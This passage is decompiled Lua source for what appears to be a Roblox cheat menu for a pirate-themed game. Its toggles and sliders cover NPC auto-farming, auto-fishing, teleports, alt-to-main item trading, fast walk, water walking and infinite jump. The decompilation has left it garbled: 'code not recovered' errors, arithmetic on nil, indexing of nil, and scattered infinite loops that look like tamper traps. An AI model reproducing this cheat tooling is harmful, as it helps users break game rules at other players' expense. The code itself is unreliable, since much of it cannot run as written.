				if not r167 then
					return
				end
				s3 = s2_2
			end
			pcall(function()
				r124_1:SetOptions(s3)
			end)
			s5_1 = table.find
			s2_3 = getgenv()
			s4_2 = not s4
			if nil ~= 0.1 then
				error("code not recovered")
			end
			if nil ~= "spawn" then
				if not (0) then
					return setContent()
				end
				(nil).Content = s2_3("Found %d nearby", 0)
				;(nil).Type = "success"
			else
				if not s2_3(s3, s4_2) then
					s5_3 = s3[1]
					getgenv().SelectedNPC = s5_3
				end
				s5_1 = r104_4
				s4_2 = r104_4.Notify
				s13 = { Title = "NPCs" }
				s2_3 = string.format
				if s3[1] ~= "None" then
					return setContent()
				else
					s9_1 = 0
					if not s9_1 then
						return setContent()
					end
				end
				s13.Content = s2_3("Found %d nearby", s9_1)
				s13.Type = "success"
				s13.Duration = 3
				s4_2(s5_1, s13)
				return
			end
			s13.Duration = 3
			s4_2(s5_1, s13)
			return
		end,
	})
	r8_21:AddToggle({
		Name = "Tween To NPC",
		Description = "Farm the selected NPC",
		Default = false,
		Flag = "TweenToNPCToggle",
		Callback = function(tweenToNPC)
			getgenv().TweenToNPC = tweenToNPC
			if not tweenToNPC and r69_1 and r69_1.Enabled then
				r70_1()
				return
			end
		end,
	})
	r8_21:AddToggle({
		Name = "Fake M1 On Block",
		Description = "Feint while the NPC blocks",
		Default = getgenv().NPCFeintOnBlock ~= false,
		Flag = "NPC_NPCFeintOnBlock",
		Callback = function(nPCNPCFeintOnBlock)
			getgenv().NPCFeintOnBlock = nPCNPCFeintOnBlock
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddToggle({
		Name = "M1 Back And Forth",
		Description = "Move back and forth while attacking",
		Default = getgenv().NPCShuffle == true,
		Flag = "NPC_NPCShuffle",
		Callback = function(nPCNPCShuffle)
			getgenv().NPCShuffle = nPCNPCShuffle
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddToggle({
		Name = "Auto Equip Weapon",
		Description = "Equip your selected weapon",
		Default = getgenv().NPCAutoEquip ~= false,
		Flag = "NPC_NPCAutoEquip",
		Callback = function(nPCNPCAutoEquip)
			getgenv().NPCAutoEquip = nPCNPCAutoEquip
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddSlider({
		Name = "NPC Offset",
		Description = "Height above the NPC",
		Min = 0,
		Max = 25,
		Suffix = " studs",
		Default = tonumber(getgenv().NPCOffsetY) or 9,
		Flag = "NPCOffsetSlider",
		Callback = function(nPCOffset)
			getgenv().NPCOffsetY = nPCOffset
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddSlider({
		Name = "Back And Forth Distance",
		Description = "Back and forth distance",
		Min = 0,
		Max = 30,
		Suffix = " studs",
		Default = math.floor(tonumber(getgenv().NPCShuffleStuds) or 12),
		Flag = "NPC_NPCShuffleStuds",
		Callback = function(nPCNPCShuffleStuds)
			getgenv().NPCShuffleStuds = nPCNPCShuffleStuds
			if r71_1 then
				if r167 then
					r71_1()
					return
				end
				return
			end
		end,
	})
	r8_21:AddSlider({
		Name = "Back And Forth Speed",
		Description = "Movement interval. Lower is faster",
		Min = 100,
		Max = 2000,
		Suffix = "ms",
		Default = math.floor((tonumber(getgenv().NPCShufflePeriod) or 0.4) * 1000 + 0.5),
		Flag = "NPC_NPCShufflePeriod",
		Callback = function(nPCNPCShufflePeriod)
			getgenv().NPCShufflePeriod = nPCNPCShufflePeriod / 1000
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddSlider({
		Name = "Fake M1 Retry",
		Description = "Delay between feints",
		Min = 1,
		Max = 15,
		Suffix = "s",
		Default = math.floor(tonumber(getgenv().NPCFeintRetry) or 5),
		Flag = "NPC_NPCFeintRetry",
		Callback = function(nPCNPCFeintRetry)
			getgenv().NPCFeintRetry = nPCNPCFeintRetry
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddSection("ETC")
	r8_21:AddToggle({
		Name = "Auto Watch Ads",
		Description = "Watch the free ads for rewards",
		Default = getgenv().autoad or false,
		Flag = "AutoAdsToggle",
		Callback = function(autoAds)
			getgenv().autoad = autoAds
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	task.spawn(function()
		while task.wait(0.5) do
			local s4, s5, s6 = pairs(r30_3)
			local t33_13_1_1, t33_13_1_2, t33_13_1_3 = v_1()
			if not (t33_13_1_1) then continue end
			local s5_1 = t33_13_1_2
			local s6_1 = t33_13_1_3
			while true do
				local s14 = "off"
				if getgenv().FarmStatusText then
					local s8, s9 = pcall(getgenv().FarmStatusText, s5_1)
					if s8 and s9 then
						s14 = tostring(s9)
					end
				end
				pcall(function()
					s6_1:Set((string.gsub(s14, ",", "")))
				end)
				local t16_31_1_1, t16_31_1_2, t16_31_1_3 = v_1()
				if t16_31_1_1 then
					s5_1 = t16_31_1_2
					s6_1 = t16_31_1_3
					continue
				end
				break
			end
		end
	end)
	r113_1:AddSection("Settings")
	r113_1:AddToggle({
		Name = "Auto Add Strength",
		Description = "Spend stat points on Strength",
		Default = getgenv().AddStrength or false,
		Flag = "AddStrengthToggle",
		Callback = function(addStrength)
			getgenv().AddStrength = addStrength
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddInput({
		Name = "Strength Limit",
		Description = "Stop adding Strength at this number (0 is no limit)",
		Default = tostring(getgenv().StrengthLimit or ""),
		Placeholder = "Number Only",
		Flag = "StrengthLimitInput",
		Callback = function(strengthLimit)
			getgenv().StrengthLimit = tonumber(strengthLimit) or 0
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddToggle({
		Name = "Auto Add Stamina",
		Description = "Spend stat points on Stamina",
		Default = getgenv().AddStamina or false,
		Flag = "AddStaminaToggle",
		Callback = function(addStamina)
			getgenv().AddStamina = addStamina
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddInput({
		Name = "Stamina Limit",
		Description = "Stop adding Stamina at this number (0 is no limit)",
		Default = tostring(getgenv().StaminaLimit or ""),
		Placeholder = "Number Only",
		Flag = "StaminaLimitInput",
		Callback = function(staminaLimit)
			getgenv().StaminaLimit = tonumber(staminaLimit) or 0
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddToggle({
		Name = "Auto Add Defense",
		Description = "Spend stat points on Defense",
		Default = getgenv().AddDefense or false,
		Flag = "AddDefenseToggle",
		Callback = function(addDefense)
			getgenv().AddDefense = addDefense
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddInput({
		Name = "Defense Limit",
		Description = "Stop adding Defense at this number (0 is no limit)",
		Default = tostring(getgenv().DefenseLimit or ""),
		Placeholder = "Number Only",
		Flag = "DefenseLimitInput",
		Callback = function(defenseLimit)
			getgenv().DefenseLimit = tonumber(defenseLimit) or 0
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddToggle({
		Name = "Auto Add Gun",
		Description = "Spend stat points on Gun Mastery",
		Default = getgenv().AddGun or false,
		Flag = "AddGunToggle",
		Callback = function(addGun)
			getgenv().AddGun = addGun
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddInput({
		Name = "Gun Limit",
		Description = "Stop adding Gun at this number (0 is no limit)",
		Default = tostring(getgenv().GunLimit or ""),
		Placeholder = "Number Only",
		Flag = "GunLimitInput",
		Callback = function(gunLimit)
			getgenv().GunLimit = tonumber(gunLimit) or 0
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddToggle({
		Name = "Auto Add Sword",
		Description = "Spend stat points on Sword Mastery",
		Default = getgenv().AddSword or false,
		Flag = "AddSwordToggle",
		Callback = function(addSword)
			getgenv().AddSword = addSword
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r113_1:AddInput({
		Name = "Sword Limit",
		Description = "Stop adding Sword at this number (0 is no limit)",
		Default = tostring(getgenv().SwordLimit or ""),
		Placeholder = "Number Only",
		Flag = "SwordLimitInput",
		Callback = function(swordLimit)
			getgenv().SwordLimit = tonumber(swordLimit) or 0
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r9_22:AddSection("Merchant")
	r15_14(r9_22, "Merchant", nil + 412582889)
	r9_22:AddToggle({
		Name = "Auto Merchant",
		Description = "Go to the Traveling Merchant and buy your picks",
		Default = getgenv().AutoMerchant or false,
		Flag = "AutoMerchantToggle",
		Callback = function(autoMerchant)
			getgenv().AutoMerchant = autoMerchant
			getgenv().AlreadyGoToMerchant = false
			getgenv().MerchantRetryAt = 0
			getgenv().MerchantFails = 0
			if not autoMerchant and not getgenv().AutoFishing and r69_1 and r69_1.Enabled then
				r70_1()
			end
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r9_22:AddSlider({
		Name = "Tween Speed (Merchant)",
		Description = "How fast you travel to the merchant",
		Min = 0,
		Max = 200,
		Default = getgenv().TweenSpeedMerchant or 70,
		Flag = "TweenSpeedMerchantSlider",
		Callback = function(tweenSpeedMerchant)
			getgenv().TweenSpeedMerchant = tweenSpeedMerchant
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	local addMultiDropdown = r9_22.AddMultiDropdown
	local r31_3 = { Name = "Select Items to Buy", Description = "What to buy from the merchant" }
	local r16_27 = r20_3(403378307, r63_1, getgenv().SelectedMerchantItems)
	r31_3.Options = r20_3(403378307, r16_27, (r52_2("MerchantItemsDropdown", 126276719)))
	r31_3.Default = r73_2(getgenv().SelectedMerchantItems)
	r31_3.Searchable = true
	r31_3.Flag = "MerchantItemsDropdown"
	r31_3.Callback = function(merchantItems)
		getgenv().SelectedMerchantItems = r73_2(merchantItems)
		if r71_1 then
			r71_1()
			return
		end
	end
	addMultiDropdown(r9_22, r31_3)
	r9_22:AddSection("Fishing")
	r15_14(r9_22, "Fishing", nil + 1410329252)
	r9_22:AddToggle({
		Name = "Auto Fishing",
		Description = "Go to the fishing spot and fish nonstop",
		Default = getgenv().AutoFishing or false,
		Flag = "AutoFishingToggle",
		Callback = function(autoFishing)
			getgenv().AutoFishing = autoFishing
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r9_22:AddSlider({
		Name = "Tween Speed (Fishing)",
		Description = "How fast you travel to the fishing spot",
		Min = 0,
		Max = 200,
		Default = getgenv().TweenSpeedFishing or 70,
		Flag = "TweenSpeedFishingSlider",
		Callback = function(tweenSpeedFishing)
			getgenv().TweenSpeedFishing = tweenSpeedFishing
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r9_22:AddMultiDropdown({
		Name = "Select Fish Bait",
		Description = "Which bait to fish with (best one first)",
		Options = { "Common Fish Bait", "Rare Fish Bait", "Legendary Fish Bait" },
		Default = r73_2(getgenv().CurrentFishBait),
		Flag = "FishBaitDropdown",
		Callback = function(fishBait)
			getgenv().CurrentFishBait = fishBait
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r9_22:AddToggle({
		Name = "Auto Buy Common Bait",
		Description = "Buy Common Fish Bait when you run low",
		Default = getgenv().BuyBait or false,
		Flag = "AutoBuyBaitToggle",
		Callback = function(autoBuyBait)
			getgenv().BuyBait = autoBuyBait
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r9_22:AddSlider({
		Name = "Buy When Lower Than",
		Description = "Buy more bait when you have less than this",
		Min = 1,
		Max = 300,
		Default = getgenv().LowerThan or 10,
		Flag = "LowerThanSlider",
		Callback = function(lowerThan)
			getgenv().LowerThan = lowerThan
			if not r71_1 then
				return
			end
			if r163(4052) > 12425 then
				r71_1()
				return
			end
			while true do
			end
		end,
	})
	r9_22:AddSlider({
		Name = "Buy Bait Amount",
		Description = "How much bait to buy each time",
		Min = 1,
		Max = 300,
		Default = getgenv().BaitAmount or 10,
		Flag = "BaitAmountSlider",
		Callback = function(baitAmount)
			getgenv().BaitAmount = baitAmount
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r10_19:AddSection("Sell Fish")
	r15_14(r10_19, "Sell", 412582889)
	r10_19:AddToggle({
		Name = "Auto Sell Fish",
		Description = "Sell the fish picked below",
		Default = getgenv().SellFish or false,
		Flag = "SellFishToggle",
		Callback = function(sellFish)
			getgenv().SellFish = sellFish
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r10_19:AddMultiDropdown({
		Name = "Select Fish to Sell",
		Description = "Which fish get sold",
		Options = r20_3(403378307, r57_3, getgenv().SelectedFish),
		Default = r73_2(getgenv().SelectedFish),
		Searchable = true,
		Flag = "SellFishDropdown",
		Callback = function(sellFish)
			getgenv().SelectedFish = sellFish
			if r71_1 then
				if r164(101) < 2926 then
					r71_1()
					return
				end
				while true do
				end
			end
		end,
	})
	r10_19:AddToggle({
		Name = "Auto Equip Best Fishing Title",
		Description = "Wear your best fishing title",
		Default = getgenv().AutoTitle or false,
		Flag = "AutoTitleToggle",
		Callback = function(autoTitle)
			getgenv().AutoTitle = autoTitle
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r11_16:AddSection("Craft Bait")
	r15_14(r11_16, "Craft", nil + 412582889)
	r11_16:AddToggle({
		Name = "Auto Craft Bait",
		Description = "Turn spare fish into the bait picked below",
		Default = getgenv().AutoCraftSelectedBait or false,
		Flag = "AutoCraftBaitToggle",
		Callback = function(autoCraftBait)
			getgenv().AutoCraftSelectedBait = autoCraftBait
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r11_16:AddMultiDropdown({
		Name = "Select Bait To Craft",
		Description = "Which bait to craft",
		Options = { "Common Fish Bait", "Rare Fish Bait", "Legendary Fish Bait" },
		Default = r73_2(getgenv().CurrentFishBaitToCraft),
		Flag = "CraftBaitDropdown",
		Callback = function(craftBait)
			getgenv().CurrentFishBaitToCraft = craftBait
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r11_16:AddSlider({
		Name = "Craft x Common Bait",
		Description = "How many Common bait to craft per trip",
		Min = 1,
		Max = 300,
		Default = getgenv().CraftAmountCommon or 50,
		Flag = "CraftAmountCommonSlider",
		Callback = function(craftAmountCommon)
			getgenv().CraftAmountCommon = craftAmountCommon
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r11_16:AddSlider({
		Name = "Craft x Rare Bait",
		Description = "How many Rare bait to craft per trip",
		Min = 1,
		Max = 300,
		Default = getgenv().CraftAmountRare or 50,
		Flag = "CraftAmountRareSlider",
		Callback = function(craftAmountRare)
			getgenv().CraftAmountRare = craftAmountRare
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r11_16:AddSlider({
		Name = "Craft x Legendary Bait",
		Description = "How many Legendary bait to craft per trip",
		Min = 1,
		Max = 300,
		Default = getgenv().CraftAmountLegendary or 50,
		Flag = "CraftAmountLegendarySlider",
		Callback = function(craftAmountLegendary)
			getgenv().CraftAmountLegendary = craftAmountLegendary
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r12_11:AddSection("Store Fruit")
	r15_14(r12_11, "Fruit", nil - 2884638044)
	r12_11:AddToggle({
		Name = "Auto Store Fruit",
		Description = "Put fruits you get into fruit storage",
		Default = getgenv().AutoStoreFruit or false,
		Flag = "AutoStoreFruitToggle",
		Callback = function(autoStoreFruit)
			getgenv().AutoStoreFruit = autoStoreFruit
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r12_11:AddToggle({
		Name = "Store Every Fruit (ignore the list)",
		Description = "Store every fruit not just the ones picked",
		Default = getgenv().StoreAllFruit or false,
		Flag = "StoreAllFruitToggle",
		Callback = function(storeAllFruit)
			if r163(315) >= 2834 then
				getgenv().StoreAllFruit = storeAllFruit
				if r71_1 then
					r71_1()
					return
				end
				return
			end
			while true do
			end
		end,
	})
	local addMultiDropdown = r12_11.AddMultiDropdown
	local r16_28 = { Name = "Select Fruit to Store", Description = "Which fruits to store" }
	local r6_64 = r20_3(403378307, r25_5, getgenv().SelectedFruitToStore)
	r16_28.Options = r20_3(nil + 403378307, r6_64, (r52_2("StoreFruitDropdown", 126276719)))
	r16_28.Default = r73_2(getgenv().SelectedFruitToStore)
	r16_28.Searchable = true
	r16_28.Flag = "StoreFruitDropdown"
	r16_28.Callback = function(storeFruit)
		getgenv().SelectedFruitToStore = r73_2(storeFruit)
		if r71_1 then
			r71_1()
			return
		end
	end
	addMultiDropdown(r12_11, r16_28)
	r12_11:AddToggle({
		Name = "Drop Fruit If It Will Not Store",
		Description = "Drop a fruit when storage will not take it",
		Default = getgenv().DropFruitOnFail or false,
		Flag = "DropFruitOnFailToggle",
		Callback = function(dropFruitOnFail)
			getgenv().DropFruitOnFail = dropFruitOnFail
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r12_11:AddToggle({
		Name = "Drop Every Fruit Not In The List",
		Description = "Drop any fruit you did not pick to store",
		Default = getgenv().DropUnlistedFruit or false,
		Flag = "DropUnlistedFruitToggle",
		Callback = function(dropUnlistedFruit)
			getgenv().DropUnlistedFruit = dropUnlistedFruit
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r108_1:AddSection("Settings")
	r108_1:AddButton({
		Name = "Buy Glider (Need 10K Peli)",
		Description = "Learn Skypian glide for 10k peli",
		Callback = function()
			if r164(3182) > 7526 then
				local s11 = { "Skypian" }
				local events = game:GetService("ReplicatedStorage"):WaitForChild("Events")
				events:WaitForChild("learnStyle"):FireServer(unpack(s11))
				return
			end
			while true do
			end
		end,
	})
	r108_1:AddToggle({
		Name = "Auto Geppo (lvl 125+) and 50k peli",
		Description = "Go to Yi and learn Geppo when you can",
		Default = getgenv().GetGeppo or false,
		Flag = "AutoGeppoToggle",
		Callback = function(autoGeppo)
			getgenv().GetGeppo = autoGeppo
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r114_1:AddSection("Teleport")
	r114_1:AddButton({
		Name = "Teleport To First Sea",
		Description = "Teleport to the First Sea",
		Callback = function()
			r101_1:Teleport(3978370137, game.Players.LocalPlayer)
		end,
	})
	r114_1:AddButton({
		Name = "Teleport To Second Sea",
		Description = "Teleport to the Second Sea",
		Callback = function()
			r101_1:Teleport(7465136166, game.Players.LocalPlayer)
		end,
	})
	r114_1:AddButton({
		Name = "Teleport To Main Menu",
		Description = "Teleport back to the main menu",
		Callback = function()
			r101_1:Teleport(1730877806, game.Players.LocalPlayer)
		end,
	})
	r114_1:AddButton({
		Name = "Teleport To Universe",
		Description = "Teleport to the Universe place",
		Callback = function()
			r101_1:Teleport(6360478118, game.Players.LocalPlayer)
		end,
	})
	r13_12:AddSection("Tween")
	r15_14(r13_12, "Tween", 412582889)
	r13_12:AddDropdown({
		Name = "Select Island",
		Description = "Choose an island",
		Options = r76_1,
		Default = r4_57(getgenv().CurrentIsland, "None", 206793394),
		Searchable = true,
		Flag = "IslandDropdown",
		Callback = function(island)
			getgenv().CurrentIsland = r75_1(island, getgenv().CurrentIsland, r76_1)
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r13_12:AddToggle({
		Name = "Tween To Island",
		Description = "Fly to the island picked above",
		Default = getgenv().StartTweenIsland or false,
		Flag = "StartTweenIslandToggle",
		Callback = function(startTweenIsland)
			getgenv().StartTweenIsland = startTweenIsland
			if not startTweenIsland and r69_1 and r69_1.Enabled then
				r70_1()
			end
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r13_12:AddSlider({
		Name = "Tween Speed",
		Description = "Island travel speed",
		Min = 0,
		Max = 200,
		Default = getgenv().TweenSpeedIsland or 100,
		Flag = "TweenSpeedIslandSlider",
		Callback = function(tweenSpeedIsland)
			getgenv().TweenSpeedIsland = tweenSpeedIsland
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	if r5_22 then
		r8_53 = r5_22
	else
		r8_53 = {}
	end
	r13_12:AddDropdown({
		Name = "Select Island (TP)",
		Description = "Where TP To Island sends you",
		Options = r8_53,
		Default = r4_57(getgenv().TPIsland, "None", 206793394),
		Searchable = true,
		Flag = "TPIslandDropdown",
		Callback = function(tPIsland)
			getgenv().TPIsland = r75_1(tPIsland, getgenv().TPIsland, r5_22)
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r13_12:AddButton({
		Name = "TP To Island",
		Description = "Teleport to the selected island",
		Primary = true,
		Callback = function()
			if getgenv().TPToIsland then
				getgenv().TPToIsland(getgenv().TPIsland)
				return
			end
		end,
	})
	r13_12:AddSlider({
		Name = "Wait For Insta TP",
		Description = "Teleport delay",
		Min = 0,
		Max = 1000,
		Suffix = "ms",
		Default = math.floor((getgenv().TPIslandHold or 0.38) * 1000),
		Flag = "TPIslandHoldSlider",
		Callback = function(tPIslandHold)
			getgenv().TPIslandHold = tPIslandHold / 1000
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r115_1:AddSection("PV")
	r115_1:AddDropdown({
		Name = "Select Where To Go",
		Description = "What to pick when joining the private server",
		Options = { "Fish", "First Sea", "Second Sea", "Trade", "Universe" },
		Default = r4_57(getgenv().WherePrivateServer, "None", nil + 206793394),
		Flag = "WherePVSDropdown",
		Callback = function(s26)
			if type(s26) == "table" then
				s26 = s26[1]
			end
			getgenv().WherePrivateServer = s26 or "None"
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r115_1:AddInput({
		Name = "Private Server Code",
		Description = "Your private server code",
		Default = tostring(getgenv().PrivateServerCode or ""),
		Placeholder = "Code Only",
		Flag = "PrivateServerCodeInput",
		Callback = function(privateServerCode)
			getgenv().PrivateServerCode = privateServerCode
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r115_1:AddToggle({
		Name = "Auto Join Private Server",
		Description = "Join your private server from the main menu",
		Default = getgenv().AutoJoinPrivateServer or false,
		Flag = "AutoJoinPrivateServerToggle",
		Callback = function(autoJoinPrivateServer)
			getgenv().AutoJoinPrivateServer = autoJoinPrivateServer
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r14_4:AddSection("Settings")
	r15_14(r14_4, "Trade", nil - 4289163310)
	r14_4:AddInput({
		Name = "Main Account (receiver)",
		Description = "Username of the account that receives items",
		Default = tostring(getgenv().TradeMainAccount or ""),
		Placeholder = "Exact username",
		Flag = "TradeMainAccountInput",
		Callback = function(tradeMainAccount)
			getgenv().TradeMainAccount = tradeMainAccount
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	local addMultiDropdown = r14_4.AddMultiDropdown
	local r4_61 = { Name = "Items the ALT sends", Description = "What the alt puts in the trade" }
	local r6_72 = r20_3(nil + 1401124670, r53_2, getgenv().TradeItemAlt)
	r4_61.Options = r20_3(403378307, r6_72, (r52_2("TradeItemAltDropdown", nil + 4014465112)))
	r4_61.Default = r73_2(getgenv().TradeItemAlt)
	r4_61.Searchable = true
	r4_61.Flag = "TradeItemAltDropdown"
	r4_61.Callback = function(tradeItemAlt)
		getgenv().TradeItemAlt = r73_2(tradeItemAlt)
		if r71_1 then
			r71_1()
			return
		end
	end
	addMultiDropdown(r14_4, r4_61)
	local addMultiDropdown = r14_4.AddMultiDropdown
	local r4_62 = { Name = "Items the MAIN sends back", Description = "What the main puts back in the trade" }
	local r6_73 = r20_3(403378307, r53_2, getgenv().TradeItemMain)
	r4_62.Options = r20_3(403378307, r6_73, (r52_2("TradeItemMainDropdown", nil + 1124023082)))
	r4_62.Default = r73_2(getgenv().TradeItemMain)
	r4_62.Searchable = true
	r4_62.Flag = "TradeItemMainDropdown"
	r4_62.Callback = function(tradeItemMain)
		getgenv().TradeItemMain = r73_2(tradeItemMain)
		if r71_1 then
			r71_1()
			return
		end
	end
	addMultiDropdown(r14_4, r4_62)
	r14_4:AddSlider({
		Name = "Main sends back (qty)",
		Description = "How many of each the main gives back",
		Min = 0,
		Max = 10,
		Default = getgenv().TradeMainSendQty or 1,
		Flag = "TradeMainSendQtySlider",
		Callback = function(tradeMainSendQty)
			getgenv().TradeMainSendQty = tradeMainSendQty
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r14_4:AddSlider({
		Name = "Wait For Trade Window",
		Description = "How long to wait for the trade to open",
		Min = 1,
		Max = 10,
		Suffix = "m",
		Default = getgenv().TradeTimeout or 1,
		Flag = "TradeTimeoutSlider",
		Callback = function(tradeTimeout)
			getgenv().TradeTimeout = tradeTimeout
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r14_4:AddToggle({
		Name = "Auto Trade",
		Description = "Trade items from the alt to the main nonstop",
		Default = getgenv().AutoTrade or false,
		Flag = "AutoTradeToggle",
		Callback = function(autoTrade)
			getgenv().AutoTrade = autoTrade
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r117_1:AddSection("Settings")
	r117_1:AddToggle({
		Name = "Disable 3D Rendering (Lower CPU Usage)",
		Description = "Disable 3D visuals to reduce load",
		Default = getgenv().LowerCPUUsage or false,
		Flag = "LowerCPUToggle",
		Callback = function(lowerCPU)
			getgenv().LowerCPUUsage = lowerCPU
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r107_1:AddToggle({
		Name = "Auto Enable Haki",
		Description = "Keep Buso Haki on",
		Default = getgenv().Buso or false,
		Flag = "AutoBusoToggle",
		Callback = function(autoBuso)
			getgenv().Buso = autoBuso
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r106_1:AddSection("Movement")
	r3_94 = getgenv()
	r126_1 = r106_1
	r2_121 = r106_1.AddToggle
	r127 = { Name = "Fast Walk", Description = "Increase walk speed" }
	r127.Default = getgenv().WalkSpeed or false
	r127.Flag = "FastWalkToggle"
	r127.Callback = function(s6)
		getgenv().WalkSpeed = s6
		if getgenv().EnableFastWalk then
			getgenv().EnableFastWalk(s6)
		end
		if r71_1 then
			r71_1()
			return
		end
	end
	r3_94.FastWalkToggleUI = r2_121(r126_1, r127)
	getgenv().KeybindList = getgenv().KeybindList or {}
	r125_2 = function(s32, s33, s34, s35)
		for _, s3 in ipairs(getgenv().KeybindList) do
			if s3.name ~= s32 then
				continue
			end
			s3.key = s34
			s3.state = s35
			return s3
		end
		local s1 = { name = s32, key = s34, state = s35 }
		if not (r65_1 <= 7697) then
			table.insert(getgenv().KeybindList, s1)
			return s1
		end
		while true do
		end
	end
	r2_123 = getgenv()
	r4_69 = getgenv().FastWalkKey
	if not (r4_69) then
		r4_69 = Enum.KeyCode.Y
	end
	r2_123.FastWalkKey = r4_69
	r10_20 = function(s6)
		local fastWalkToggleUI = getgenv().FastWalkToggleUI
		local s2
		if s6 ~= nil then
			s2 = s6 == true
			if fastWalkToggleUI and fastWalkToggleUI.Set then
				pcall(function()
					fastWalkToggleUI:Set(s2)
				end)
			end
		else
			local s12 = getgenv().WalkSpeed == true
			if fastWalkToggleUI then
				if fastWalkToggleUI.Get then
					local s2_1, s3 = pcall(function()
						return fastWalkToggleUI:Get()
					end)
					if s2_1 then
						s12 = boolOrKeep(s3, s12)
					end
				end
				s2 = not s12 == true
				if fastWalkToggleUI.Set then
					pcall(function()
						fastWalkToggleUI:Set(s2)
					end)
				end
			else
				s2 = not s12 == true
			end
		end
		getgenv().WalkSpeed = s2
		if getgenv().EnableFastWalk then
			pcall(getgenv().EnableFastWalk, s2)
		end
		if r71_1 then
			r71_1()
			return s2
		end
		return s2
	end
	r106_1:AddKeybind({
		Name = "Fast Walk Key",
		Description = "Press to turn Fast Walk on and off. Esc clears it",
		Default = getgenv().FastWalkKey,
		Flag = "FastWalkKey",
		Callback = function(fastWalkKey)
			getgenv().FastWalkKey = fastWalkKey
		end,
		OnPress = function()
			local s9 = r10_20()
			local s3 = r104_4
			local notify = r104_4.Notify
			local s11 = { Title = "Fast Walk" }
			local s4_1
			if s9 then
				s4_1 = string.format("on - %d studs/s", math.floor(tonumber(getgenv().FastWalkSpeed) or 60))
				s4_1 = s4_1 or "off"
			else
				s4_1 = "off"
			end
			s11.Content = s4_1
			local s5_1
			if s9 then
				s5_1 = "success"
			else
				s5_1 = "info"
			end
			s11.Type = s5_1
			s11.Duration = 2
			notify(s3, s11)
		end,
	})
	local r128 = function()
		if not (r65_1 < 7691) then
			return getgenv().FastWalkKey
		end
		while true do
		end
	end
	local r129 = function()
		return getgenv().WalkSpeed == true
	end
	r125_2("Fast Walk", 437657400, r128, r129)
	r106_1:AddSlider({
		Name = "Fast Walk Speed",
		Description = "Walk speed",
		Min = 0,
		Max = 80,
		Suffix = " studs/s",
		Default = math.floor((tonumber(getgenv().FastWalkSpeed) or 60) + 0.5),
		Flag = "FastWalkSpeedSlider",
		Callback = function(fastWalkSpeed)
			getgenv().FastWalkSpeed = fastWalkSpeed
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r106_1:AddToggle({
		Name = "Walk On Water",
		Description = "Walk on water",
		Default = getgenv().walkOnWater or false,
		Flag = "WalkOnWaterToggle",
		Callback = function(walkOnWater)
			getgenv().walkOnWater = walkOnWater
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r3_97 = getgenv()
	r128_1 = r106_1
	r2_126 = r106_1.AddToggle
	r129_1 = { Name = "Infinite Jump", Description = "Jump while in the air" }
	r129_1.Default = getgenv().FakeGeppo or false
	r129_1.Flag = "FakeGeppoToggle"
	r129_1.Callback = function(s20)
		getgenv().FakeGeppo = s20
		if r71_1 then
			r71_1()
			return
		end
	end
	r3_97.FakeGeppoToggleUI = r2_126(r128_1, r129_1)
	r106_1:AddSlider({
		Name = "Infinite Jump Power",
		Description = "Air jump strength",
		Min = 20,
		Max = 150,
		Suffix = " studs/s",
		Default = math.floor(tonumber(getgenv().FakeGeppoPower) or 60),
		Flag = "FakeGeppoPowerSlider",
		Callback = function(fakeGeppoPower)
			getgenv().FakeGeppoPower = fakeGeppoPower
			if r71_1 then
				r71_1()
				if r64_1 <= 4188 then
					while true do
					end
				end
			end
		end,
	})
	r7_35 = math.floor
	r8_60 = (tonumber(getgenv().FakeGeppoCooldown) or 0.25) * 1000
	r9_24 = r8_60 + 0.5
	r106_1:AddSlider({
		Name = "Infinite Jump Cooldown",
